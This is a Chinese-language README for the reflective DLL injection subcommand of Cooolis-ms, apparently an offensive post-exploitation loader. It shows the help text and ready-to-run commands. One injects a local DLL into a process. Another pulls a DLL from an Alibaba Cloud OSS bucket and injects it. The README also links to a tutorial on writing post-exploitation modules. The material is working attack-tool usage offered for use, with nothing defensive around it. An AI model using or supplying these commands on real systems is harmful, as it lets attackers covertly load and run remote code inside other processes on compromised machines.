## 基本说明

```
[~\Documents\Cooolis-ms\Cooolis-ms-Loader\Release]> .\Cooolis-ms.exe reflective -h
Reflective DLL injection
Usage: C:\Users\Administrator\Documents\Cooolis-ms\Cooolis-ms-Loader\Release\Cooolis-ms.exe reflective [OPTIONS]

Options:
  -h,--help                   Print this help message and exit
  -f,--file TEXT:FILE         Reflective DLL Path
  -u,--uri TEXT               Reflective DLL URI
  -b,--bucket TEXT            Reflective DLL OSS Bucket
  -p,--pid UINT=17640         Reflective Inject Process Id
```


reflective子命令目前有两种使用方式：

- 从本地注入反射DLL
- 从阿里云OSS服务器上获取反射DLL进行注入 （这个比较酷）

## 从本地注入反射DLL

```
[~\Documents\Cooolis-ms\Cooolis-ms-Loader\Release]> .\Cooolis-ms.exe reflective -f .\reflective86.dll
[+] Injected the .\reflective86.dll DLL into process : 104
```

## 从阿里云OSS服务器上获取反射DLL进行注入（这个比较酷）

```
Cooolis-ms.exe reflective -u /reflective86.dll -b bucketname.oss.aliyuncs.cn
```

注意：默认`-p`参数值为当前进程PID

## 编写自己的反射DLL

- [通过反射DLL注入来构建后渗透模块（第一课）](https://payloads.online/archivers/2020-03-02/1)

## 关于其他

如果你觉得这个项目不错，请给我一个Star～


## issue

[我要提交建议或问题](https://github.com/Rvn0xsy/Cooolis-ms/issues)

## LICENSE

[GNU General Public License v3.0](https://github.com/Rvn0xsy/Cooolis-ms/blob/master/LICENSE)